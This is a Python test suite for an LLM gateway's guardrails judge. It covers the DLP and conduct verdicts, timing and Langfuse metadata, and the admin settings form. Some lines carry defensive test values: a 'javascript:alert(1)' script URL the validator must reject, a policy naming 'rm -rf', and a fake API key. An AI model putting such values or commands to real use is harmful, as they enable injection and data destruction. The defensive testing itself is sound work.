        assert judge.post.call_count == 1                                       # output_local is off
        # Both models did their work: both are billed.
        assert sorted(r.backend for r in db_session.exec(select(UsageLog)).all()) == ["azure", "vllm"]

    def test_overflow_is_judged_by_the_cloud_scopes(self, client):
        async def plan(*a, **k):
            return ("azure", "azure-gpt-4", "test-llm")

        judge = _judge(_CLEAN)
        with _on(_settings(input_cloud={"mode": "block"}), judge), _downstream(client) as down, \
             patch("app.routers.v1_api._overflow_plan", plan):
            resp = _chat(client, text="hello")
        assert resp.status_code == 200 and resp.headers.get("X-Overflow")
        assert "/responses" in down.urls[0]
        assert "OUTSIDE cloud provider" in _asked(judge)["messages"][0]["content"]

    def test_a_cloud_budget_fallback_is_an_on_prem_request(self, client):
        judge = _judge(_CLEAN)
        with _on(_settings(input_cloud={"mode": "block"}, input_local={"mode": "block"}), judge), \
             _downstream(client), patch("app.routers.v1_api._cloud_budget_gate", AsyncMock(return_value=False)):
            assert _chat(client, text="hello", model="azure-gpt-4").status_code == 200
        assert judge.post.call_count == 1
        assert "company's OWN servers" in _asked(judge)["messages"][0]["content"]


# ---------------------------------------------------------------------------
# Langfuse
# ---------------------------------------------------------------------------

class _FakeMeta:
    """A request-meta dict for tests: the test app has no RequestMetaMiddleware."""
    meta: dict = {}

    @classmethod
    def reset(cls):
        cls.meta.clear()
        cls.meta["start_monotonic"] = time.monotonic()

    @classmethod
    def stash(cls, direction, value):
        cls.meta.setdefault("guardrails", {})[direction] = value


class TestWhatTheJudgeCosts:
    """The judge's own time (``latency_ms``) and how long the request or its
    answer was held for the verdict (``waited_ms``): the same under block,
    nothing held under monitor."""

    @staticmethod
    def _slow(reply, seconds=0.05):
        async def judge_call(*a, **k):
            await asyncio.sleep(seconds)
            return reply
        return _judge(side_effect=judge_call)

    def test_block_holds_the_request_for_the_judges_time(self, client):
        seen = _Seen()
        with _on(_settings(input_local={"mode": "block"}, output_local={"mode": "block"}), self._slow(_CLEAN)), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client):
            assert _chat(client).status_code == 200
        for direction in ("input", "output"):
            verdict = seen.settled(direction)
            assert verdict["latency_ms"] >= 40 and verdict["waited_ms"] >= verdict["latency_ms"]

    def test_monitor_holds_nothing(self, client):
        seen = _Seen()
        with _on(_settings(input_local={"mode": "monitor"}), self._slow(_LEAK)), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client):
            assert _chat(client).status_code == 200
            verdict = seen.settled("input")
        assert verdict["latency_ms"] >= 40 and "waited_ms" not in verdict

    def test_a_stream_judged_as_it_comes_counts_every_call_and_only_the_time_it_held(self, test_user):
        # Five words, a call every two: the first two run beside the stream, the end waits for the third.
        text, verdict = _live(_Model([_delta(w) for w in _WORDS] + _END), self._slow(_CLEAN, 0.03), test_user, every=2)
        assert _FINISH in text and verdict["checks"] >= 2
        assert verdict["latency_ms"] >= 25 * verdict["checks"]             # all its calls together
        assert 25 <= verdict["waited_ms"] <= verdict["latency_ms"] + 500   # held at the end only, never longer than the calls

    def test_the_two_are_scores_and_metadata(self):
        from app.services.observability import build_guardrails_scores, guardrails_metadata
        held = {"input": dict(TestLangfuse._IN, mode="block", waited_ms=312.0),
                "output": dict(TestLangfuse._OUT, waited_ms=501.5)}
        scores = {s["name"]: s for s in build_guardrails_scores(held)}
        assert (scores["guardrails_judge_ms"]["value"], scores["guardrails_wait_ms"]["value"]) == (810.5, 813.5)
        assert scores["guardrails_judge_ms"]["data_type"] == scores["guardrails_wait_ms"]["data_type"] == "NUMERIC"
        meta = guardrails_metadata(held)
        assert (meta["guardrails_input_waited_ms"], meta["guardrails_output_waited_ms"]) == (312.0, 501.5)
        # A verdict the judge was never asked for has no time to report.
        skipped = {"input": {"scope": "input_local", "status": "skipped", "action": "pass", "latency_ms": None}}
        assert not {"guardrails_judge_ms", "guardrails_wait_ms"} & {s["name"] for s in build_guardrails_scores(skipped)}


class TestLangfuse:

    _IN = {"scope": "input_cloud", "status": "violation", "action": "flag", "categories": ["credentials"],
           "latency_ms": 310.5, "detail": None, "tokens": 320, "model": "judge-llm", "mode": "monitor", "on_failure": "open"}
    _OUT = {"scope": "output_cloud", "status": "violation", "action": "block", "categories": ["dangerous_command", "credentials"],
            "latency_ms": 500.0, "detail": None, "tokens": 400, "model": "judge-llm", "mode": "block", "on_failure": "closed",
            "reason": "it deletes things"}

    def test_scores_tags_and_metadata(self):
        from app.services.observability import build_guardrails_scores, guardrails_categories, guardrails_metadata
        guardrails = {"input": self._IN, "output": self._OUT}
        scores = {(s["name"], s["value"]) for s in build_guardrails_scores(guardrails)}
        assert scores == {
            ("guardrails_input", "violation"), ("guardrails_output", "violation"), ("guardrails_action", "block"),
            # One per direction, naming its scope: what the weekly report counts the four scopes by.
            ("guardrails_verdict", "input_cloud:violation"), ("guardrails_verdict", "output_cloud:violation"),
            ("guardrails_category", "credentials"), ("guardrails_category", "dangerous_command"),
            # Chartable: the judge's time, and what of it the request was held for (nothing here).
            ("guardrails_judge_ms", 810.5), ("guardrails_wait_ms", 0.0)}
        assert guardrails_categories(guardrails) == ["credentials", "dangerous_command"]
        meta = guardrails_metadata(guardrails)
        assert meta["guardrails_input_scope"] == "input_cloud" and meta["guardrails_output_on_failure"] == "closed"
        assert meta["guardrails_output_reason"] == "it deletes things" and meta["guardrails_model"] == "judge-llm"
        assert "guardrails_input_detail" not in meta and "guardrails_input_reason" not in meta
        assert "guardrails_output_checks" not in meta and "guardrails_input_images" not in meta
        more = guardrails_metadata({"input": dict(self._IN, images=2, images_unjudged=3), "output": dict(self._OUT, checks=5)})
        assert (more["guardrails_input_images"], more["guardrails_input_images_unjudged"], more["guardrails_output_checks"]) == (2, 3, 5)
        assert build_guardrails_scores(None) == [] and guardrails_metadata(None) == {}

    def test_a_verdict_not_in_yet_reads_pending(self):
        from app.services.guardrails import Pending
        from app.services.observability import resolve_guardrails
        pending = Pending(_settings(), "output_local")
        assert resolve_guardrails({"input": self._IN, "output": pending})["output"]["status"] == "pending"
        pending.skip("the request failed")
        assert resolve_guardrails({"output": pending})["output"] == pending.resolve()
        assert pending.resolve()["status"] == "skipped" and pending.resolve()["detail"] == "the request failed"
        assert resolve_guardrails({}) is None and resolve_guardrails(None) is None

    def test_a_blocked_input_gets_a_generation_of_its_own(self, client):
        recs = []
        with _on(_settings(input_cloud={"mode": "block"}), _judge(_LEAK)), _downstream(client), \
             patch("app.services.guardrails.get_langfuse", return_value=MagicMock()), \
             patch("app.services.guardrails.record_generation", recs.append):
            assert _chat(client, model="azure-gpt-4").status_code == 400
        assert len(recs) == 1
        rec = recs[0]
        assert rec.blocked and rec.backend == "azure" and rec.endpoint == "/azure/v1/chat/completions"
        assert rec.error == "guardrails blocked input: violation (credentials)"
        assert rec.guardrails["input"]["action"] == "block" and rec.usage["total"] == 0
        assert rec.input_payload is None and rec.output_payload is None      # I/O capture is off

    def test_with_capture_on_a_refused_request_keeps_what_was_asked(self, client, monkeypatch):
        """No proxy ever saw the request, so the record takes its input from
        the request itself, in the shape a proxy would have captured."""
        monkeypatch.setenv("LANGFUSE_CAPTURE_IO", "true")
        recs = []
        with _on(_settings(input_cloud={"mode": "block"}), _judge(_LEAK)), _downstream(client), \
             patch("app.services.guardrails.get_langfuse", return_value=MagicMock()), \
             patch("app.services.guardrails.record_generation", recs.append):
            assert _chat(client, text="my key is sk-test-1234", model="azure-gpt-4").status_code == 400
        assert recs[0].input_payload == [{"role": "user", "content": "my key is sk-test-1234"}]
        assert recs[0].output_payload is None and recs[0].usage["total"] == 0

    def test_the_generation_waits_for_the_answers_verdict(self, client):
        release = threading.Event()

        async def slow(*a, **k):
            while not release.is_set():
                await asyncio.sleep(0.01)
            return _DANGER

        recs = []
        with _on(_settings(output_local={"mode": "monitor"}), _judge(side_effect=slow)), _downstream(client, _TOOL_CALL), \
             patch("app.services.billing.get_langfuse", return_value=MagicMock()), \
             patch("app.services.billing.get_request_meta", return_value=_FakeMeta.meta), \
             patch("app.services.guardrails.set_guardrails_result", _FakeMeta.stash), \
             patch("app.services.billing.record_generation", recs.append):
            _FakeMeta.reset()
            assert _chat(client).status_code == 200
            assert recs == []                                             # deferred: the answer is not judged yet
            release.set()
            deadline = time.monotonic() + 3
            while not recs and time.monotonic() < deadline:
                time.sleep(0.01)
        assert len(recs) == 1
        from app.services.observability import resolve_guardrails
        assert resolve_guardrails(recs[0].guardrails)["output"]["action"] == "flag"

    def test_the_generation_carries_both_verdicts(self):
        from app.services.observability import GenerationRecord, record_generation
        lf = MagicMock()
        gen = lf.start_observation.return_value
        rec = GenerationRecord(
            username="alice", user_id="1", endpoint="/v1/chat/completions", backend="vllm",
            model_alias="test-llm", real_model="real", model_type="llm",
            usage={"input": 1, "output": 1, "total": 2}, cost={"total": 0.0}, output_tokens=1,
            guardrails={"input": self._IN, "output": self._OUT},
        )
        with patch("app.services.observability.get_langfuse", return_value=lf), \
             patch("langfuse.propagate_attributes", create=True) as attrs:
            record_generation(rec)
        tags = attrs.call_args.kwargs["tags"]
        assert "guardrails_input:violation" in tags and "guardrails_output:violation" in tags
        assert "guardrails_category:credentials" in tags and "guardrails_category:dangerous_command" in tags
        names = {c.kwargs["name"] for c in gen.score.call_args_list}
        assert {"guardrails_input", "guardrails_output", "guardrails_action", "guardrails_category"} <= names
        metadata = lf.start_observation.call_args.kwargs["metadata"]
        assert metadata["guardrails_input_action"] == "flag" and metadata["guardrails_output_categories"] == ["dangerous_command", "credentials"]


# ---------------------------------------------------------------------------
# Admin: the card and its routes
# ---------------------------------------------------------------------------

def _form(**over) -> dict:
    form = {
        "enabled": ["off", "on"], "base_url": "http://judge:8000/v1/", "api_key": "", "model": "judge-llm",
        "vision": ["off"], "thinking": ["off", "on"], "structured_output": ["off"], "max_images": "6", "timeout_s": "8", "max_chars": "6000", "max_tokens": "1024",
        "request_extra": '{"chat_template_kwargs": {"enable_thinking": false}}',
        "instructions": "", "unavailable_message": "",
        "apply_to": "users", "endpoints": ["chat_completions", "messages"], "exempt_users": "app_a, bob\napp_a",
        # What both groups share in a scope.
        "input_cloud:parts": ["user_text", "tool_results", "images"],
        "output_cloud:stream": "after", "output_cloud:stream_every": "40",
        "output_local:stream": "hold", "output_local:stream_every": "25",
        # DLP.
        "dlp:block_message": "Blocked.",
        "dlp:input_cloud:mode": "block", "dlp:input_cloud:on_failure": "closed",
        "dlp:input_cloud:policy": "No contracts.\r\nNo designs.",
        "dlp:input_local:mode": "off", "dlp:input_local:on_failure": "open", "dlp:input_local:policy": "",
        "dlp:output_cloud:mode": "monitor", "dlp:output_cloud:on_failure": "open", "dlp:output_cloud:policy": "",
        "dlp:output_local:mode": "block", "dlp:output_local:on_failure": "open", "dlp:output_local:policy": "No rm -rf.",
        # Conduct: watching what is sent to the cloud, off elsewhere.
        "conduct:block_message": "Not allowed here.",
        "conduct:input_cloud:mode": "monitor", "conduct:input_cloud:on_failure": "open",
        "conduct:input_cloud:policy": "The gateway is for work.",
        "conduct:input_local:mode": "off", "conduct:input_local:on_failure": "open", "conduct:input_local:policy": "",
        "conduct:output_cloud:mode": "off", "conduct:output_cloud:on_failure": "open", "conduct:output_cloud:policy": "",
        "conduct:output_local:mode": "off", "conduct:output_local:on_failure": "open", "conduct:output_local:policy": "",
        "cat_name": ["credentials", "", "project_falcon"], "cat_group": ["dlp", "conduct", "dlp"],
        "cat_description": ["Keys and passwords.", "an empty row", "Anything naming project Falcon."],
        "cat_user_message": ["", "", "Material of project Falcon\n stays inside the company."],
        "cat_rule:input_cloud": ["block", "block", "block"], "cat_rule:input_local": ["flag", "block", "ignore"],
        "cat_rule:output_cloud": ["flag", "block", "flag"], "cat_rule:output_local": ["ignore", "block", "ignore"],
    }
    form.update(over)
    return form


def _settings_script(client) -> str:
    """The script of the admin page's cards, as the page loads it."""
    page = client.get("/admin", headers=web_auth_header(**_ADMIN)).text
    return client.get(re.search(r'src="(/static/js/admin/settings\.js[^"]*)"', page).group(1)).text


class TestAdmin:

    def _post(self, client, path="/admin/guardrails", stored=None, **over):
        stored = stored or guardrails_settings()
        with patch("app.routers.admin.security.get_guardrails_settings", return_value=stored), \
             patch("app.routers.admin.security.set_guardrails_settings") as save:
            resp = client.post(path, data=_form(**over), headers={**web_auth_header(**_ADMIN), "Accept": "application/json"})
        return resp, save

    def test_the_card_is_on_the_security_tab(self, client, admin_user):
        body = client.get("/admin", headers=web_auth_header(**_ADMIN)).text
        at = body.index('id="guardrails" data-section')
        assert body.index('data-panel="security"') < at < body.index('data-panel="limits"')
        for needle in ('name="dlp:input_cloud:mode"', 'name="output_local:stream"', 'name="conduct:input_local:on_failure"',
                       'name="conduct:output_local:policy"', 'name="dlp:block_message"', 'name="conduct:block_message"',
                       'data-guardrails-group="dlp"', 'data-guardrails-group="conduct"', 'name="input_cloud:parts"',
                       'name="cat_user_message"',
                       'value="dangerous_command"', "/admin/guide#guardrails", "Fail closed — refuse (503)",
                       "Hold until judged", "data-guardrails-category-template", "Judge as it comes",
                       'name="output_cloud:stream_every"', 'name="max_images"', 'type="file" name="test_image"',
                       'type="checkbox" name="thinking"', 'type="checkbox" name="structured_output" value="on" checked'):
            assert needle in body, needle
        assert 'name="input_cloud:mode"' not in body                      # a mode is a group's, never a scope's
        # A category is listed under its own group, and its row says which.
        dlp = body.index('guardrails-group" data-guardrails-group="dlp"')
        conduct = body.index('guardrails-group" data-guardrails-group="conduct"')
        assert dlp < body.index('value="credentials"') < conduct < body.index('value="dangerous_command"')
        assert body.count('name="cat_group" value="dlp"') == 5 and body.count('name="cat_group" value="conduct"') == 4

    def test_the_card_never_shows_the_judges_key(self, client, admin_user):
        stored = _settings(api_key="judge-secret-key")
        with patch("app.routers.admin.security.get_guardrails_settings", return_value=stored):
            body = client.get("/admin", headers=web_auth_header(**_ADMIN)).text
        assert "judge-secret-key" not in body and "•••••••• (set)" in body

    def test_save(self, client, admin_user):
        resp, save = self._post(client, stored=_settings(api_key="old-key"))
        assert resp.status_code == 200, resp.text
        v = save.call_args.args[0]
        assert v["enabled"] is True and v["vision"] is False and v["api_key"] == "old-key"   # blank keeps the stored key
        assert v["thinking"] is True and v["structured_output"] is False
        assert v["base_url"] == "http://judge:8000/v1" and v["model"] == "judge-llm"
        assert (v["timeout_s"], v["max_chars"], v["max_tokens"], v["max_images"]) == (8.0, 6000, 1024, 6)
        assert v["request_extra"] == {"chat_template_kwargs": {"enable_thinking": False}}
        assert v["apply_to"] == "users" and v["exempt_users"] == ["app_a", "bob"]
        assert v["endpoints"] == ["chat_completions", "messages"]
        assert v["input_cloud"] == {"parts": ["user_text", "tool_results", "images"]}
        assert v["dlp"]["input_cloud"] == {"mode": "block", "on_failure": "closed", "policy": "No contracts.\nNo designs."}
        assert v["input_local"] == {"parts": []}
        assert v["output_local"] == {"stream": "hold", "stream_every": 25}
        assert v["dlp"]["output_local"] == {"mode": "block", "on_failure": "open", "policy": "No rm -rf."}
        assert v["dlp"]["block_message"] == "Blocked." and v["conduct"]["block_message"] == "Not allowed here."
        assert v["conduct"]["input_cloud"] == {"mode": "monitor", "on_failure": "open", "policy": "The gateway is for work."}
        assert v["conduct"]["output_local"]["mode"] == "off"
        assert list(v["categories"]) == ["credentials", "project_falcon"]                   # the empty row is dropped
        assert v["categories"]["project_falcon"] == {
            "group": "dlp", "description": "Anything naming project Falcon.",
            "user_message": "Material of project Falcon stays inside the company.",     # one line, as typed over two
            "input_cloud": "block", "input_local": "ignore", "output_cloud": "flag", "output_local": "ignore"}
        assert v["categories"]["credentials"]["user_message"] == ""
        assert "old-key" not in resp.text

    def test_what_is_saved_is_what_is_read(self, client, admin_user, guardrails_file):
        from app.core import config
        resp, save = self._post(client)
        config.set_guardrails_settings(save.call_args.args[0])
        read = config.get_guardrails_settings()
        assert read["active"] and read["input_cloud"]["on_failure"] == "closed" and read["output_local"]["stream"] == "hold"
        assert (read["output_local"]["stream_every"], read["max_images"]) == (25, 6)
        assert read["thinking"] is True and read["structured_output"] is False
        assert read["dlp"]["block_message"] == "Blocked." and read["instructions_default"]
        # Each group as it was set, and the scope's own mode worked out from both.
        assert read["dlp"]["input_cloud"]["mode"] == "block" and read["conduct"]["input_cloud"]["mode"] == "monitor"
        assert read["input_cloud"]["groups"] == ["dlp", "conduct"] and read["input_cloud"]["mode"] == "block"
        assert read["output_cloud"]["groups"] == ["dlp"] and read["output_cloud"]["mode"] == "monitor"

    def test_a_form_without_the_two_switches_keeps_what_is_stored(self, client, admin_user):
        form = {k: v for k, v in _form().items() if k not in ("thinking", "structured_output")}
        stored = _settings(thinking=True, structured_output=False)
        with patch("app.routers.admin.security.get_guardrails_settings", return_value=stored), \
             patch("app.routers.admin.security.set_guardrails_settings") as save:
            resp = client.post("/admin/guardrails", data=form, headers={**web_auth_header(**_ADMIN), "Accept": "application/json"})
        assert resp.status_code == 200, resp.text
        assert save.call_args.args[0]["thinking"] is True and save.call_args.args[0]["structured_output"] is False
        defaults, save = self._post(client, thinking=["off"], structured_output=["off", "on"])
        assert save.call_args.args[0]["thinking"] is False and save.call_args.args[0]["structured_output"] is True

    def test_unticked_and_a_cleared_key(self, client, admin_user):
        resp, save = self._post(client, stored=_settings(api_key="old-key"), enabled=["off"], clear_api_key="on")
        v = save.call_args.args[0]
        assert v["enabled"] is False and v["api_key"] == ""

    @pytest.mark.parametrize("over", [
        {"base_url": "javascript:alert(1)"}, {"timeout_s": "0"}, {"timeout_s": "nan"}, {"max_chars": "5"},
        {"max_tokens": "many"}, {"apply_to": "nobody"}, {"dlp:input_cloud:mode": "nuke"},
        {"conduct:output_local:on_failure": "ajar"}, {"conduct:input_local:mode": ""}, {"output_cloud:stream": "sometimes"},
        {"output_cloud:stream_every": "0"}, {"output_local:stream_every": "2001"}, {"output_local:stream_every": "often"},
        {"max_images": "0"}, {"max_images": "17"},
        {"request_extra": "[1]"}, {"request_extra": "{oops"}, {"request_extra": '{"model": "other"}'},
        {"cat_name": ["Bad Name", "", "x"]}, {"cat_name": ["dup", "", "dup"]},
        {"cat_user_message": ["x" * 301, "", ""]},
        {"cat_rule:input_cloud": ["explode", "block", "block"]},
        {"cat_group": ["dlp", "dlp", "ethics"]},
        {"dlp:input_cloud:policy": "p" * 8001}, {"conduct:output_cloud:policy": "p" * 8001},
        {"dlp:block_message": "m" * 501}, {"conduct:block_message": "m" * 501},
        {"base_url": ""}, {"model": ""},                 # a scope is on: the judge must be set
    ])
    def test_a_bad_value_is_refused_and_nothing_is_written(self, client, admin_user, over):
        resp, save = self._post(client, **over)
        assert resp.status_code == 400, over
        save.assert_not_called()

    def test_a_form_without_the_users_sentences_keeps_the_stored_ones(self, client, admin_user):
        """A page loaded before the field existed posts no ``cat_user_message``: a save from it must not wipe them."""
        stored = guardrails_settings(categories={"credentials": {"group": "dlp", "user_message": "Never paste a secret."}})
        form = _form()
        del form["cat_user_message"]
        with patch("app.routers.admin.security.get_guardrails_settings", return_value=stored), \
             patch("app.routers.admin.security.set_guardrails_settings") as save:
            resp = client.post("/admin/guardrails", data=form, headers={**web_auth_header(**_ADMIN), "Accept": "application/json"})
        assert resp.status_code == 200, resp.text
        saved = save.call_args.args[0]["categories"]
        assert saved["credentials"]["user_message"] == "Never paste a secret." and saved["project_falcon"]["user_message"] == ""

    def test_the_audit_row_names_what_changed_and_never_a_policys_text(self, client, admin_user):
        notes = {}
        with patch("app.routers.admin.security.audit.note", lambda **fields: notes.update(fields)):
            self._post(client)
        changes = notes["guardrails_changes"]
        assert "dlp.input_cloud.mode: 'off' → 'block'" in changes and "dlp.input_cloud.on_failure: 'open' → 'closed'" in changes
        assert "dlp.input_cloud.policy" in changes and "output_local.stream: 'live' → 'hold'" in changes
        assert "conduct.input_cloud.mode: 'off' → 'monitor'" in changes and "conduct.input_cloud.policy" in changes
        assert "dlp.block_message" in changes and "conduct.block_message" in changes
        assert "output_local.stream_every: 40 → 25" in changes and "max_images: 4 → 6" in changes
        assert "thinking: False → True" in changes and "structured_output: True → False" in changes
        assert "category project_falcon: added" in changes and "category personal_data: removed" in changes
        assert any(c.startswith("category credentials: ") for c in changes)
        assert "api_key" not in changes
        assert not any("contracts" in c or "Falcon." in c or "for work" in c or "Blocked." in c for c in changes)
        assert not any("stays inside" in c for c in changes)
        # A sentence for the user that changed is named, like a description, and not quoted.
        stored = guardrails_settings(categories={"credentials": {
            "group": "dlp", "description": "Keys and passwords.", "user_message": "An older sentence.",
            "input_cloud": "block", "input_local": "flag", "output_cloud": "flag", "output_local": "ignore"}})
        with patch("app.routers.admin.security.audit.note", lambda **fields: notes.update(fields)):
            self._post(client, stored=stored)
        assert "category credentials: user message" in notes["guardrails_changes"]

    def test_try_a_text_uses_the_forms_values_unsaved(self, client, admin_user):
        judge = _judge(_verdict(True, ["project_falcon"], "it names the project"))
        with patch("app.services.guardrails.get_judge_client", return_value=judge):
            resp, save = self._post(client, "/admin/guardrails/test", test_scope="input_cloud", test_text="Falcon wing drawings")
        assert resp.status_code == 200, resp.text
        out = resp.json()
        assert (out["ok"], out["status"], out["action"], out["mode"]) == (True, "violation", "block", "block")
        assert out["categories"] == ["project_falcon"] and out["reason"] == "it names the project"
        # What each group makes of it, and the mode each is really in there.
        assert out["groups"] == {"dlp": "block", "conduct": "pass"}
        assert out["modes"] == {"dlp": "block", "conduct": "monitor"}
        # ... and what the client would be told, the category by the sentence written for the user.
        assert out["client_message"] == "Blocked. (project_falcon: Material of project Falcon stays inside the company.)"
        save.assert_not_called()
        asked = _asked(judge)
        assert asked["model"] == "judge-llm" and asked["chat_template_kwargs"] == {"enable_thinking": False}
        assert "No contracts.\nNo designs." in asked["messages"][0]["content"]
        assert "The gateway is for work." in asked["messages"][0]["content"]      # both groups, one request
        assert judge.post.call_count == 1
        assert "- project_falcon: Anything naming project Falcon." in asked["messages"][0]["content"]
        assert "Falcon wing drawings" in asked["messages"][1]["content"]

    def test_try_a_text_says_what_a_dead_judge_would_do(self, client, admin_user):
        dead = _judge(side_effect=httpx.ConnectError("refused"))
        with patch("app.services.guardrails.get_judge_client", return_value=dead):
            closed, _ = self._post(client, "/admin/guardrails/test", test_scope="input_cloud")
            opened, _ = self._post(client, "/admin/guardrails/test", test_scope="output_local")
        assert (closed.json()["ok"], closed.json()["failed_closed"], closed.json()["detail"]) == (False, True, "ConnectError")
        assert (opened.json()["ok"], opened.json()["failed_closed"], opened.json()["action"]) == (False, False, "pass")

    def test_try_an_image(self, client, admin_user):
        import base64
        png = b"\x89PNG\r\n\x1a\n" + b"0" * 40
        judge = _judge(_verdict(True, ["credentials"], "the screenshot shows a key"))

        def post(image=("slide.png", png, "image/png"), **over):
            with patch("app.routers.admin.security.get_guardrails_settings", return_value=guardrails_settings()), \
                 patch("app.routers.admin.security.set_guardrails_settings") as save, \
                 patch("app.services.guardrails.get_judge_client", return_value=judge):
                resp = client.post(
                    "/admin/guardrails/test", data=_form(test_scope="input_cloud", **over), files={"test_image": image},
                    headers={**web_auth_header(**_ADMIN), "Accept": "application/json"})
            save.assert_not_called()
            return resp

        refused = post()                                           # the form says the judge reads no images
        assert refused.status_code == 400 and "VLM" in refused.json()["detail"] and judge.post.call_count == 0
        resp = post(vision=["off", "on"], test_text="what is on this slide?")
        assert resp.status_code == 200, resp.text
        assert (resp.json()["images"], resp.json()["status"], resp.json()["action"]) == (1, "violation", "block")
        shown = _asked(judge)["messages"][1]["content"]
        assert shown[-1] == {"type": "image_url", "image_url": {
            "url": "data:image/png;base64," + base64.b64encode(png).decode()}}
        assert "what is on this slide?" in shown[0]["text"]
        alone = post(vision=["off", "on"])                         # an image and no text: the sample is not added
        assert alone.status_code == 200 and "poem" not in json.dumps(_asked(judge, 1))
        assert post(("notes.txt", b"hello", "text/plain"), vision=["off", "on"]).status_code == 400
        with patch("app.routers.admin.security._GUARDRAILS_TEST_IMAGE_MAX", 16):
            assert post(vision=["off", "on"]).status_code == 400
        assert judge.post.call_count == 2

    def test_try_a_text_says_which_field_the_judges_server_refused(self, client, admin_user):
        unknown = make_httpx_response(400, {"error": "Unrecognized request argument"})
        judge = _judge(side_effect=lambda *a, **k: unknown if "response_format" in k["json"] else _CLEAN)
        with patch("app.services.guardrails.get_judge_client", return_value=judge):
            resp, _ = self._post(client, "/admin/guardrails/test", test_scope="input_cloud", structured_output=["off", "on"])
        assert resp.status_code == 200 and resp.json()["ok"] and resp.json()["refused_fields"] == ["response_format"]
        assert resp.json()["thought"] is False and resp.json()["thinking_asked"] is True      # the form ticks thinking

    def test_try_a_text_says_when_the_model_thought_all_the_same(self, client, admin_user):
        """Thinking is off on the card, the server did not take the switch,
        and the model thought: the admin is told, verdict or no verdict."""
        thought = make_httpx_response(200, {"choices": [{"finish_reason": "stop", "message": {
            "content": '{"violation": false, "categories": [], "reason": ""}', "reasoning_content": "Let me look."}}]})
        with patch("app.services.guardrails.get_judge_client", return_value=_judge(thought)):
            resp, _ = self._post(client, "/admin/guardrails/test", test_scope="input_cloud", thinking=["off"])
        assert resp.json()["ok"] and resp.json()["thought"] is True and resp.json()["thinking_asked"] is False
        body = _settings_script(client)
        assert "the model thought before it answered" in body and "the switch did not reach it" in body

    def test_try_a_text_shows_what_the_judges_server_said(self, client, admin_user):
        refusing = _judge(make_httpx_response(400, {"error": {"message": "reasoning_effort: Input should be 'low'"}}))
        with patch("app.services.guardrails.get_judge_client", return_value=refusing):
            resp, _ = self._post(client, "/admin/guardrails/test", test_scope="input_cloud")
        assert resp.json()["detail"] == "HTTP 400"
        (line,) = resp.json()["server_said"]
        assert line.startswith("HTTP 400") and line.endswith(": reasoning_effort: Input should be 'low'")
        assert "the judge\\'s server said: " in _settings_script(client)

    def test_try_a_text_needs_a_scope(self, client, admin_user):
        resp, _ = self._post(client, "/admin/guardrails/test", test_scope="everything")
        assert resp.status_code == 400

    def test_trying_is_not_audited_and_saving_is(self):
        from app.services import audit
        assert ("POST", "/admin/guardrails/test") in audit._NOT_AUDITED
        assert ("POST", "/admin/guardrails") not in audit._NOT_AUDITED

    def test_requires_admin(self, client):
        for path in ("/admin/guardrails", "/admin/guardrails/test"):
            resp = client.post(path, data=_form(), headers=web_auth_header(sub="testuser", scopes=["read"]))
            assert resp.status_code in (401, 403), path

    def test_the_guide_says_what_is_in_force(self, client, admin_user):
        with patch("app.routers.admin.guide.get_guardrails_settings",
                   return_value=_settings(input_cloud={"mode": "block", "on_failure": "closed"})):
            body = client.get("/admin/guide", headers=web_auth_header(**_ADMIN)).text
        assert 'id="guardrails"' in body and 'id="guardrails-on-failure"' in body and 'id="guardrails-streams"' in body
        assert 'id="guardrails-groups"' in body
        assert "DLP: input_cloud block · Conduct: input_cloud block" in body
        assert "DLP: input_cloud closed · Conduct: input_cloud closed" in body
        assert "Conduct: dangerous_command, jailbreak, harmful_content" in body
        assert 'id="guardrails-judge-request"' in body and "thinking off · structured output on" in body
        assert 'id="guardrails-images"' in body and "output_cloud live every 40 · output_local live every 40" in body
        assert "judge does not read images · up to 4 · input_cloud on · input_local on" in body


class TestStatusRow:

    def _row(self, settings, last=None, probe=None):
        from app.services import guardrails, system_status
        with patch("app.services.system_status.config.get_guardrails_settings", return_value=settings), \
             patch.object(guardrails, "_last_call", last):
            return system_status._guardrails_row(probe)

    @staticmethod
    def _probe(ok, detail):
        """A result of the background status check, as ``status_probe.fresh_results`` gives it."""
        return {"ok": ok, "detail": detail, "checked": "2026-12-14 14:30",
                "since": "2026-12-14 09:00" if ok else "2026-12-14 14:05", "s_ago": 120.0}

    def test_the_judges_server_by_the_status_check(self):
        on = _settings(input_cloud={"mode": "block", "on_failure": "closed"})
        # This worker has judged nothing yet, and the judge's server is known to be there.
        row = self._row(on, probe=self._probe(True, "answered, and serves the judge model"))
        assert row["state"] == "ok" and row["label"] == "Answering"
        # Not answering is every worker's news, and says what it does to the traffic.
        row = self._row(on, probe=self._probe(False, "not reached (ConnectError)"))
        assert row["state"] == "attention" and len(row["problems"]) == 1
        assert "input_cloud refuses its traffic (fails closed)" in " ".join(row["lines"])
        # This worker's own call that got no verdict stays its own news.
        row = self._row(on, (time.monotonic() - 5, "timeout", "no verdict within 10s"),
                        self._probe(True, "answered, and serves the judge model"))
        assert row["state"] == "attention" and row["label"] == "Judge not judging" and row["problems"] == []

    def test_off(self):
        assert self._row(guardrails_settings())["state"] == "off"
        assert self._row(_settings())["state"] == "off"                   # enabled, every scope off

    def test_on_and_not_used_yet_is_idle_never_ok(self):
        assert self._row(_settings(input_cloud={"mode": "monitor"}))["state"] == "idle"

    def test_judging(self):
        row = self._row(_settings(input_cloud={"mode": "block"}), (time.monotonic() - 5, "clean", ""))
        assert row["state"] == "ok" and "input_cloud (DLP block, Conduct block)" in " ".join(row["lines"])

    def test_a_judge_that_gives_no_verdict_says_what_that_does_to_traffic(self):
        last = (time.monotonic() - 5, "error", "ConnectError")
        opened = self._row(_settings(input_cloud={"mode": "block"}), last)
        assert opened["state"] == "attention" and "served all the same, unjudged" in " ".join(opened["lines"])
        closed = self._row(_settings(input_cloud={"mode": "block", "on_failure": "closed"},
                                     output_local={"mode": "monitor"}), last)
        text = " ".join(closed["lines"])
        assert "ConnectError" in text and "input_cloud refuses its traffic (fails closed)" in text
